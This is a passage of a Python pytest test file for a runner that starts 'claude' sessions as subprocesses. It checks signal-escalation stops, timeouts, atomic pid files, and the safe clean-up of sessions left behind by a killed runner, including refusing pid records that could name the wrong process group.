    """`should_stop` that says yes once the stand-in session is ready, and keeps its answers."""

    def __init__(self, folder: Path) -> None:
        self.ready, self.answers = folder / "ready", []

    def __call__(self) -> bool:
        self.answers.append(self.ready.exists())
        return self.answers[-1]


def ended_by(tmp_path: Path) -> str:
    return (tmp_path / "ended-by").read_text()


@pytest.mark.parametrize("ignored, signal_seen", [((), "SIGINT"), (("SIGINT",), "SIGTERM")],
                         ids=["stops-on-sigint", "deaf-to-sigint-then-sigterm"])
def test_a_stop_request_sends_sigint_first_then_sigterm(tmp_path: Path, ignored,
                                                        signal_seen: str) -> None:
    claude = stoppable_claude(tmp_path, ignored=ignored)
    should_stop = StopWhenReady(tmp_path)
    started = time.monotonic()
    result = run_session(request(tmp_path, claude, timeout_seconds=30, should_stop=should_stop,
                                 poll_seconds=0.1))
    assert result.state == "stopped"
    assert result.session_id == "S-1"
    assert should_stop.answers[-1] is True and should_stop.answers.count(True) == 1  # first yes
    assert ended_by(tmp_path) == signal_seen
    assert time.monotonic() - started < 20


def test_a_stop_request_ends_a_session_deaf_to_sigint_and_sigterm_with_sigkill(
        tmp_path: Path) -> None:
    claude = stoppable_claude(tmp_path, ignored=("SIGINT", "SIGTERM"))
    started = time.monotonic()
    result = run_session(request(tmp_path, claude, timeout_seconds=120,
                                 should_stop=StopWhenReady(tmp_path), poll_seconds=0.1))
    assert result.state == "stopped"
    assert result.exit_code == -signal.SIGKILL
    assert time.monotonic() - started < 30  # not the stand-in's own 60 s


def test_a_session_stopped_after_writing_its_result_keeps_that_result(tmp_path: Path) -> None:
    claude = stoppable_claude(tmp_path, result_on_stop=result_record(total_cost_usd=0.03))
    result = run_session(request(tmp_path, claude, should_stop=StopWhenReady(tmp_path),
                                 poll_seconds=0.1))
    assert (result.state, result.cost_usd) == ("stopped", 0.03)
    assert result.ending["result_last"] is True


#: A stand-in with no signal handler of its own: the signal that ends it shows in its exit
#: code however soon it comes, so the test does not wait on a handler being in place.
SLEEPER = """#!{python}
import json, time
print(json.dumps({init!r}), flush=True)
time.sleep(60)
"""


def test_with_should_stop_the_clock_still_ends_it_with_the_clocks_signals(tmp_path: Path) -> None:
    claude = tmp_path / "bin" / "claude"
    claude.parent.mkdir()
    claude.write_text(SLEEPER.format(python=sys.executable, init=INIT))
    claude.chmod(0o755)
    result = run_session(request(tmp_path, claude, timeout_seconds=1,
                                 should_stop=lambda: False, poll_seconds=0.2))
    assert result.state == "timed_out"
    assert result.exit_code == -signal.SIGTERM  # never the gentler SIGINT


def test_a_session_that_ends_before_any_stop_is_not_stopped(tmp_path: Path) -> None:
    claude = fake_claude(tmp_path, [INIT, result_record()])
    result = run_session(request(tmp_path, claude, should_stop=lambda: False, poll_seconds=0.05))
    assert result.state == "finished"


@pytest.mark.parametrize("poll_seconds", [None, 0, -1, float("nan"), float("inf"), True])
def test_should_stop_needs_a_poll_interval_above_zero(tmp_path: Path, poll_seconds) -> None:
    claude = fake_claude(tmp_path, [INIT, result_record()])
    with pytest.raises(ValueError):
        run_session(request(tmp_path, claude, should_stop=lambda: False,
                            poll_seconds=poll_seconds))
    assert not (tmp_path / "session.jsonl").exists()  # refused before anything started


# ---------------------------------------------------------------- the pid file and leftovers

#: A stand-in that reads the pid file once it is there, as the session it names.
PEEK = '''#!{python}
import json, os, time
from pathlib import Path

pid_file = Path({pid_file!r})
deadline = time.monotonic() + 20
while not pid_file.exists() and time.monotonic() < deadline:
    time.sleep(0.02)
seen = json.loads(pid_file.read_text()) if pid_file.exists() else None
leftovers = sorted(p.name for p in pid_file.parent.iterdir() if p.name.startswith("."))
Path({out!r}).write_text(json.dumps({{"seen": seen, "me": os.getpid(), "group": os.getpgid(0),
                                     "leftovers": leftovers}}))
print(json.dumps({init!r}))
'''


def test_the_pid_file_names_the_session_while_it_runs_and_is_removed_after(
        tmp_path: Path) -> None:
    pid_file = tmp_path / "logs" / "session.pid"
    pid_file.parent.mkdir()
    claude = tmp_path / "bin" / "claude"
    claude.parent.mkdir()
    claude.write_text(PEEK.format(python=sys.executable, pid_file=str(pid_file),
                                  out=str(tmp_path / "peek.json"), init=INIT))
    claude.chmod(0o755)

    run_session(request(tmp_path, claude, pid_path=pid_file, session_id=LEFT))

    peek = json.loads((tmp_path / "peek.json").read_text())
    assert set(peek["seen"]) == {"pid", "pgid", "started", "session_id"}
    assert peek["seen"]["session_id"] == LEFT
    assert peek["seen"]["pid"] == peek["seen"]["pgid"] == peek["me"] == peek["group"]
    assert isinstance(peek["seen"]["started"], str) and peek["seen"]["started"]
    assert peek["leftovers"] == []  # written through a temp file that is gone once renamed
    assert not pid_file.exists()  # removed once the session was over


@pytest.mark.parametrize("ids, named", [
    ({"session_id": LEFT}, LEFT),
    ({"resume_id": "S-asked"}, "S-asked"),  # a resumed session goes on under the id it had
    ({"session_id": LEFT, "resume_id": "S-asked"}, LEFT),
    ({}, None),
], ids=["new-id", "resumed", "both", "neither"])
def test_the_pid_file_names_the_session_id_it_runs_under(tmp_path: Path, ids: dict,
                                                         named: str | None) -> None:
    # A pid file naming no session could never be trusted later: a resumed step's must
    # name the session it resumed, the one its ledger step records.
    pid_file = tmp_path / "logs" / "session.pid"
    pid_file.parent.mkdir()
    claude = tmp_path / "bin" / "claude"
    claude.parent.mkdir()
    claude.write_text(PEEK.format(python=sys.executable, pid_file=str(pid_file),
                                  out=str(tmp_path / "peek.json"), init=INIT))
    claude.chmod(0o755)

    run_session(request(tmp_path, claude, pid_path=pid_file, **ids))

    assert json.loads((tmp_path / "peek.json").read_text())["seen"]["session_id"] == named


def test_the_pid_file_is_whole_before_it_takes_its_name(tmp_path: Path, monkeypatch) -> None:
    # Written to a temp file beside it, then renamed: a reader sees all of it or nothing.
    real, renamed = os.replace, []

    def replace(source, destination) -> None:
        renamed.append((Path(destination), Path(destination).exists(),
                        json.loads(Path(source).read_text())))
        real(source, destination)

    monkeypatch.setattr(starter.os, "replace", replace)
    pid_file = tmp_path / "session.pid"
    starter.write_pid_file(pid_file, os.getpid(), LEFT)
    ((destination, existed, record),) = renamed
    assert (destination, existed) == (pid_file, False)
    assert record == json.loads(pid_file.read_text())
    assert [p.name for p in tmp_path.iterdir()] == ["session.pid"]  # no temp file left


def test_a_session_whose_start_time_cannot_be_read_is_stopped_and_not_named(
        tmp_path: Path, monkeypatch) -> None:
    # A pid file with no start time could never be trusted later, so none is written.
    claude = stoppable_claude(tmp_path)
    asked = []
    monkeypatch.setattr(starter, "process_start", lambda pid: asked.append(pid))
    try:
        with pytest.raises(OSError):
            run_session(request(tmp_path, claude, pid_path=tmp_path / "session.pid",
                                session_id=LEFT))
        (session,) = asked
        assert gone(session)
        assert not (tmp_path / "session.pid").exists()
    finally:
        for session in asked:
            kill_group(session)


def test_the_group_scan_asks_ps_for_two_columns_and_reads_them(monkeypatch) -> None:
    asked = []
    recorded = "    1 Ss  \n  605 Z   \n  605 Z+  \n  606 S+  \n  606 Z   \n"

    def run(argv, **options):
        asked.append(argv)
        return subprocess.CompletedProcess(argv, 0, stdout=recorded, stderr="")

    monkeypatch.setattr(starter.subprocess, "run", run)
    assert starter._live_members(605) is False  # only zombies
    assert starter._live_members(606) is True
    assert starter._live_members(999) is False
    assert asked[0] == ["ps", "-A", "-o", "pgid=", "-o", "stat="]


def test_a_session_whose_pid_file_cannot_be_written_is_stopped(tmp_path: Path,
                                                               monkeypatch) -> None:
    claude = stoppable_claude(tmp_path)
    named = []

    def cannot_write(path: Path, pid: int, session_id: str | None) -> None:
        named.append(pid)
        raise OSError("no space left on device")

    monkeypatch.setattr(starter, "write_pid_file", cannot_write)
    try:
        with pytest.raises(OSError):
            run_session(request(tmp_path, claude, pid_path=tmp_path / "session.pid"))
        (session,) = named
        assert gone(session)  # not left running with nothing to find it by
    finally:
        for session in named:
            kill_group(session)


#: Runs one session with a pid file in a child process, which the test then kills hard,
#: as a runner killed by the system: the session goes on running in its own group.
CHILD = """
import sys
from pathlib import Path

from goals.runner.claude import SessionRequest, run_session

folder = Path(sys.argv[1])
run_session(SessionRequest(
    prompt="p", cwd=folder, model=None, plugin_dir=folder, add_dir=folder, allowed_tools=["Read"],
    budget_usd=1.0, timeout_seconds=120, log_path=folder / "session.jsonl",
    claude_bin=str(folder / "bin" / "claude"), pid_path=folder / "session.pid",
    session_id="S-left"))
"""


def wait_for(path: Path, seconds: float = 30) -> None:
    deadline = time.monotonic() + seconds
    while not path.exists():
        if time.monotonic() > deadline:
            pytest.fail(f"{path.name} never appeared")
        time.sleep(0.05)


def gone(pid: int, seconds: float = 10) -> bool:
    deadline = time.monotonic() + seconds
    while time.monotonic() < deadline:
        try:
            os.kill(pid, 0)
        except ProcessLookupError:
            return True
        time.sleep(0.05)
    return False


#: The real one, for clean-up while a test's recorder stands in for os.killpg.
REAL_KILLPG = os.killpg


def kill_group(pid: int) -> None:
    try:
        REAL_KILLPG(pid, signal.SIGKILL)
    except (ProcessLookupError, PermissionError):
        pass


@pytest.fixture
def leave_running(tmp_path: Path):
    """Leave a session running, as a runner killed hard does: its pid file stays too.

    Called with the signals the stand-in session ignores; gives the pid file and the pid.
    """
    left = []

    def leave(ignored: tuple[str, ...] = ()) -> tuple[Path, int]:
        stoppable_claude(tmp_path, ignored=ignored)
        child = subprocess.Popen([sys.executable, "-c", CHILD, str(tmp_path)],
                                 env={**os.environ, "PYTHONPATH": str(SRC)})
        pid_file = tmp_path / "session.pid"
        wait_for(pid_file)
        wait_for(tmp_path / "ready")  # its signal handlers are in place
        child.kill()
        child.wait(timeout=30)
        session = json.loads(pid_file.read_text())["pid"]
        left.append(session)
        return pid_file, session

    yield leave
    for session in left:
        kill_group(session)


@pytest.mark.parametrize("ignored", [(), ("SIGTERM",)], ids=["stops-on-sigterm", "needs-sigkill"])
def test_a_session_left_by_a_killed_runner_is_stopped_from_its_pid_file(leave_running,
                                                                        ignored) -> None:
    pid_file, session = leave_running(ignored)
    os.kill(session, 0)  # still running after its runner died

    said = stop_leftover(pid_file, LEFT)

    assert said is not None and str(session) in said and "stopped" in said
    assert gone(session)
    assert not pid_file.exists()


def test_no_pid_file_means_nothing_to_stop(tmp_path: Path) -> None:
    assert stop_leftover(tmp_path / "session.pid", LEFT) is None


def test_a_pid_file_whose_session_already_ended_is_cleared(tmp_path: Path) -> None:
    ended = subprocess.Popen([sys.executable, "-c", "pass"], start_new_session=True)
    ended.wait()
    pid_file = tmp_path / "session.pid"
    pid_file.write_text(json.dumps({"pid": ended.pid, "pgid": ended.pid, "started": "x",
                                    "session_id": LEFT}))
    said = stop_leftover(pid_file, LEFT)
    assert said is not None and str(ended.pid) in said and "ended" in said
    assert not pid_file.exists()


#: A session's own process that starts a helper in its group, notes the helper's pid,
#: then ends when told to; the helper runs on.
LEADER = """
import subprocess, sys, time
from pathlib import Path

folder = Path(sys.argv[1])
helper = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
(folder / "helper.pid").write_text(str(helper.pid))
while not (folder / "go").exists():
    time.sleep(0.02)
"""


def start_leader(tmp_path: Path) -> tuple[subprocess.Popen, Path, int]:
    """A session's own process, named in a pid file while it runs, with a helper in its group;
    it ends once told to, and nothing reaps it yet."""
    leader = subprocess.Popen([sys.executable, "-c", LEADER, str(tmp_path)],
                              start_new_session=True)
    pid_file = tmp_path / "session.pid"
    starter.write_pid_file(pid_file, leader.pid, LEFT)  # while it runs, as run_session does
    wait_for(tmp_path / "helper.pid")
    helper = int((tmp_path / "helper.pid").read_text())
    (tmp_path / "go").write_text("")
    deadline = time.monotonic() + 30
    while not starter._zombie(leader.pid):  # ended, and this test has not reaped it
        assert time.monotonic() < deadline, "the leader never ended"
        time.sleep(0.02)
    return leader, pid_file, helper


def test_a_session_whose_own_process_is_gone_but_whose_group_lives_needs_a_person(
        tmp_path: Path, signals_sent) -> None:
    # With its own process gone, nothing ties the group to the session any more: a pid
    # file the session could have edited might name another group with no leader.
    leader, pid_file, helper = start_leader(tmp_path)
    try:
        leader.wait(timeout=30)  # reaped: its pid is gone, its helper runs on in its group
        with pytest.raises(RuntimeError) as raised:
            stop_leftover(pid_file, LEFT)
        assert str(leader.pid) in str(raised.value)
        assert [sent for sent in signals_sent if sent[1] != 0] == []  # nothing signalled
        assert pid_file.exists()  # kept for the person
        os.kill(helper, 0)
    finally:
        kill_group(leader.pid)


def test_a_session_whose_own_process_is_unreaped_has_its_group_stopped(tmp_path: Path) -> None:
    # Ended but not reaped (a zombie): ps still gives its start time, which must match.
    leader, pid_file, helper = start_leader(tmp_path)
    try:
        said = stop_leftover(pid_file, LEFT)
        assert said is not None and str(leader.pid) in said
        assert gone(helper)
        assert not pid_file.exists()
    finally:
        kill_group(leader.pid)
        leader.wait(timeout=30)


def test_an_unreaped_process_with_another_start_time_is_left_alone(tmp_path: Path,
                                                                   signals_sent) -> None:
    leader, pid_file, helper = start_leader(tmp_path)
    try:
        record = json.loads(pid_file.read_text())
        pid_file.write_text(json.dumps({**record, "started": "Thu Jan  1 00:00:00 1970"}))
        said = stop_leftover(pid_file, LEFT)
        assert said is not None and "left alone" in said
        assert [sent for sent in signals_sent if sent[1] != 0] == []
        os.kill(helper, 0)
    finally:
        kill_group(leader.pid)
        leader.wait(timeout=30)


@pytest.fixture
def other_process():
    """A live process in a group of its own that no session started."""
    proc = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"],
                            start_new_session=True)
    yield proc
    kill_group(proc.pid)
    proc.wait()


def test_a_session_ended_but_not_yet_reaped_counts_as_gone(tmp_path: Path,
                                                           other_process) -> None:
    # Its parent (this test) is alive and does not reap it, as a container's first
    # process may never do: after the signal it stays as a zombie.
    pid_file = tmp_path / "session.pid"
    starter.write_pid_file(pid_file, other_process.pid, LEFT)
    started = time.monotonic()

    said = stop_leftover(pid_file, LEFT)

    assert said is not None and "stopped" in said
    assert time.monotonic() - started < 3  # not the wait for SIGKILL
    assert not pid_file.exists()
    other_process.wait(timeout=10)


@pytest.fixture
def signals_sent():
    """Every (group, signal) stop_leftover asks for; none is sent.

    Put back by this fixture itself, not by monkeypatch: the autouse fixtures make
    monkeypatch first, so it would be undone only after other fixtures that kill
    their processes with the real os.killpg.
    """
    sent: list[tuple[int, int]] = []
    real = os.killpg
    os.killpg = lambda pgid, sig: sent.append((pgid, int(sig)))
    try:
        yield sent
    finally:
        os.killpg = real


def refused_records(live: int, in_my_group: int) -> list[tuple[str, dict]]:
    started = starter.process_start(live)
    mine = os.getpgrp()
    return [
        ("pid 1", {"pid": 1, "pgid": 1, "started": started, "session_id": LEFT}),
        ("pid not leading the group", {"pid": live, "pgid": in_my_group, "started": started,
                                       "session_id": LEFT}),
        ("this runner's own group", {"pid": mine, "pgid": mine,
                                     "started": starter.process_start(mine),
                                     "session_id": LEFT}),
        ("no start time", {"pid": live, "pgid": live, "started": None, "session_id": LEFT}),
        ("another session's id", {"pid": live, "pgid": live, "started": started,
                                  "session_id": "S-other"}),
        ("no session id", {"pid": live, "pgid": live, "started": started, "session_id": None}),
    ]


@pytest.mark.parametrize("case", range(6),
                         ids=["pid-1", "pid-not-pgid", "own-group", "no-start-time",
                              "another-session-id", "no-session-id"])
def test_a_pid_file_that_could_name_the_wrong_group_is_refused_and_nothing_is_signalled(
        tmp_path: Path, other_process, signals_sent, case: int) -> None:
    helper = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
    try:
        name, record = refused_records(other_process.pid, helper.pid)[case]
        pid_file = tmp_path / "session.pid"
        pid_file.write_text(json.dumps(record))
        with pytest.raises(ValueError):
            stop_leftover(pid_file, LEFT)
        assert signals_sent == []
        assert pid_file.exists()  # kept for the person to look at
        assert other_process.poll() is None and helper.poll() is None
    finally:
        helper.kill()
        helper.wait()


def test_a_pid_now_used_by_a_process_with_another_start_time_is_left_alone(
        tmp_path: Path, other_process, signals_sent) -> None:
    pid = other_process.pid
    pid_file = tmp_path / "session.pid"
    pid_file.write_text(json.dumps({"pid": pid, "pgid": pid,
                                    "started": "Thu Jan  1 00:00:00 1970", "session_id": LEFT}))

    said = stop_leftover(pid_file, LEFT)

    assert said is not None and "left alone" in said
    assert signals_sent == []
    assert other_process.poll() is None
    assert not pid_file.exists()


def test_a_pid_now_used_by_a_process_in_another_group_is_left_alone(tmp_path: Path,
                                                                    signals_sent) -> None:
    # Recorded as leading its own group, but the process with that pid now does not.
    helper = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
    try:
        pid_file = tmp_path / "session.pid"
        pid_file.write_text(json.dumps({"pid": helper.pid, "pgid": helper.pid,
                                        "started": starter.process_start(helper.pid),
                                        "session_id": LEFT}))

        said = stop_leftover(pid_file, LEFT)

        assert said is not None and "left alone" in said
        assert signals_sent == []
        assert helper.poll() is None
        assert not pid_file.exists()
    finally:
        helper.kill()
        helper.wait()


def test_a_start_time_that_cannot_be_read_again_leaves_the_session_and_the_file(
        tmp_path: Path, other_process, monkeypatch, signals_sent) -> None:
    pid = other_process.pid
    pid_file = tmp_path / "session.pid"
    pid_file.write_text(json.dumps({"pid": pid, "pgid": pid, "started": "recorded",
                                    "session_id": LEFT}))
    monkeypatch.setattr(starter, "process_start", lambda pid: None)
    with pytest.raises(RuntimeError):
        stop_leftover(pid_file, LEFT)
    assert signals_sent == []
    assert other_process.poll() is None
    assert pid_file.exists()  # kept for the person to look at


@pytest.mark.parametrize("text", [
    "", "not json", "[]", '{"pid": 5}',
    '{"pid": "5", "pgid": 5, "started": "x", "session_id": "S-left"}',
    '{"pid": true, "pgid": 5, "started": "x", "session_id": "S-left"}',
    '{"pid": 0, "pgid": 5, "started": "x", "session_id": "S-left"}',
    '{"pid": 5, "pgid": 5, "started": 7, "session_id": "S-left"}',
    '{"pid": 5, "pgid": 5, "started": "x", "session_id": 7}',
    '{"pid": 5, "pgid": 5, "started": "x", "session_id": "S-left", "x": 1}',
    '{"pid": 2147483648, "pgid": 2147483648, "started": "x", "session_id": "S-left"}',
    '{"pid": 5, "pgid": 5, "started": "x"}',
], ids=["empty", "not-json", "a-list", "keys-missing", "pid-text", "pid-bool", "pid-0",
        "start-not-text", "session-id-not-text", "a-key-too-many", "pid-past-the-largest",
        "no-session-id-key"])
def test_a_pid_file_that_is_not_a_pid_record_is_refused_and_kept(tmp_path: Path, signals_sent,
                                                                 text: str) -> None:
    pid_file = tmp_path / "session.pid"
    pid_file.write_text(text)
    with pytest.raises(ValueError):
        stop_leftover(pid_file, LEFT)
    assert signals_sent == []
    assert pid_file.exists()


# --- An interrupt while a session is being stopped ------------------------------------------

#: A session deaf to SIGINT and SIGTERM that notes each one it gets, so a test can act at the
#: moment the stopping has begun, with no sleep to guess it.
NOTING = '''#!{python}
import json, os, signal, time
from pathlib import Path

noted = Path({noted!r})


def note(signum, frame):
    with noted.open("a") as out:
        out.write(signal.Signals(signum).name + "\\n")


for name in ("SIGINT", "SIGTERM"):
    signal.signal(getattr(signal, name), note)
print(json.dumps({init!r}), flush=True)
Path({ready!r}).write_text(str(os.getpid()))
time.sleep(60)
'''


def noting_claude(tmp_path: Path) -> Path:
    script = tmp_path / "bin" / "claude"
    script.parent.mkdir(exist_ok=True)
    script.write_text(NOTING.format(python=sys.executable, init=INIT,
                                    noted=str(tmp_path / "noted"), ready=str(tmp_path / "ready")))
    script.chmod(0o755)
    return script


def noted(tmp_path: Path) -> list[str]:
    path = tmp_path / "noted"
    return path.read_text().split() if path.exists() else []


def interrupt_once_noted(tmp_path: Path, signal_noted: str, send: int) -> threading.Thread:
    """Send `send` to this process once the session has noted `signal_noted`: the runner is
    then waiting to escalate."""
    def watch() -> None:
        deadline = time.monotonic() + 30
        while signal_noted not in noted(tmp_path) and time.monotonic() < deadline:
            time.sleep(0.02)
        os.kill(os.getpid(), send)

    thread = threading.Thread(target=watch, daemon=True)
    thread.start()
    return thread


@contextmanager
def sigterm_raises_keyboard_interrupt():
    """As the unattended command does: SIGTERM takes the Ctrl-C path."""
    def interrupt(signum, frame):
        raise KeyboardInterrupt

    before = signal.signal(signal.SIGTERM, interrupt)
    try:
        yield
    finally:
        signal.signal(signal.SIGTERM, before)


@pytest.fixture
def sigint_raises_keyboard_interrupt():
    """Python's own SIGINT handler for one test, then the old one back, also when it fails.
    Pytest started with SIGINT ignored (a shell background job, or `trap '' INT`) has no
    handler, so a SIGINT the test sends to itself would raise nothing."""
    before = signal.signal(signal.SIGINT, signal.default_int_handler)
    try:
        yield
    finally:
        signal.signal(signal.SIGINT, before)


@pytest.mark.usefixtures("sigint_raises_keyboard_interrupt")
def test_an_interrupt_during_a_stop_requests_escalation_does_not_leave_the_session(
        tmp_path: Path) -> None:
    # A stop request sends SIGINT, waits, then SIGTERM, then SIGKILL. One Ctrl-C in those
    # waits must not end them early: the session would be left running, with its pid file.
    claude = noting_claude(tmp_path)
    pid_file = tmp_path / "session.pid"
    watcher = interrupt_once_noted(tmp_path, "SIGINT", signal.SIGINT)
    with pytest.raises(KeyboardInterrupt):
        run_session(request(tmp_path, claude, timeout_seconds=120,
                            should_stop=StopWhenReady(tmp_path), poll_seconds=0.1,
                            pid_path=pid_file))
    watcher.join(5)
    pid = int((tmp_path / "ready").read_text())
    if not gone(pid, seconds=1):
        kill_group(pid)
        pytest.fail("the session was left running")
    assert noted(tmp_path) == ["SIGINT", "SIGTERM"]  # then SIGKILL, which cannot be noted
    assert not pid_file.exists()


def test_a_signal_after_the_clock_ran_out_does_not_leave_the_session(tmp_path: Path) -> None:
    claude = noting_claude(tmp_path)
    pid_file = tmp_path / "session.pid"
    started = time.monotonic()
    with sigterm_raises_keyboard_interrupt():
        watcher = interrupt_once_noted(tmp_path, "SIGTERM", signal.SIGTERM)
        with pytest.raises(KeyboardInterrupt):
            run_session(request(tmp_path, claude, timeout_seconds=1, pid_path=pid_file))
        watcher.join(5)
    pid = int((tmp_path / "ready").read_text())
    if not gone(pid, seconds=1):
        kill_group(pid)
        pytest.fail("the session was left running")
    assert not pid_file.exists()
    assert time.monotonic() - started < 15  # the clock, one 3 s wait, SIGKILL: no longer


@pytest.mark.usefixtures("sigint_raises_keyboard_interrupt")
def test_an_interrupt_while_what_a_session_left_is_stopped_waits_until_it_is_gone(
        tmp_path: Path) -> None:
    claude = leaving_claude(tmp_path, deaf=True)
    pid_file = tmp_path / "session.pid"
    try:
        watcher = interrupt_once_noted(tmp_path, "SIGTERM", signal.SIGINT)
        with pytest.raises(KeyboardInterrupt):
            run_session(request(tmp_path, claude, pid_path=pid_file))
        watcher.join(5)
        assert gone(int((tmp_path / "helper.pid").read_text()), seconds=1)
        assert not pid_file.exists()
    finally:
        kill_helper(tmp_path)


class Interrupted:
    """A stand-in for a session's process: its first wait is cut by an interrupt, and it
    ends once SIGKILL reaches its group (os.killpg is recorded)."""

    pid = 4242

    def __init__(self) -> None:
        self.waits: list[float | None] = []
        self.killed = False

    def wait(self, timeout: float | None = None) -> int:
        self.waits.append(timeout)
        if len(self.waits) == 1:
            raise KeyboardInterrupt
        if self.killed:
            return -9
        raise subprocess.TimeoutExpired("claude", timeout)


def test_stop_group_finishes_its_escalation_on_time_then_raises_the_interrupt(
        monkeypatch) -> None:
    proc, sent = Interrupted(), []

    def killpg(pgid: int, signum: int) -> None:
        sent.append((pgid, signal.Signals(signum).name))
        proc.killed = proc.killed or signum == signal.SIGKILL
        if len(sent) > 2:
            raise ProcessLookupError

    monkeypatch.setattr(starter.os, "killpg", killpg)
    with pytest.raises(KeyboardInterrupt):
        starter.stop_group(proc, starter.CLOCK_SIGNALS)
    assert sent[:2] == [(4242, "SIGTERM"), (4242, "SIGKILL")]
    # The interrupted wait goes on to the same deadline, never a fresh 3 s.
    assert proc.waits[0] == 3 and 0 <= proc.waits[1] <= 3


def test_stop_group_with_no_interrupt_is_unchanged(monkeypatch) -> None:
    class Ends:
        pid, waits = 4243, []

        def wait(self, timeout=None):
            self.waits.append(timeout)
            return 0

    proc, sent = Ends(), []

    def killpg(pgid: int, signum: int) -> None:
        sent.append(signal.Signals(signum).name)
        if len(sent) > 1:
            raise ProcessLookupError

    monkeypatch.setattr(starter.os, "killpg", killpg)
    starter.stop_group(proc, starter.STOP_SIGNALS)
    assert sent == ["SIGINT", "SIGTERM"] and proc.waits == [3, None]
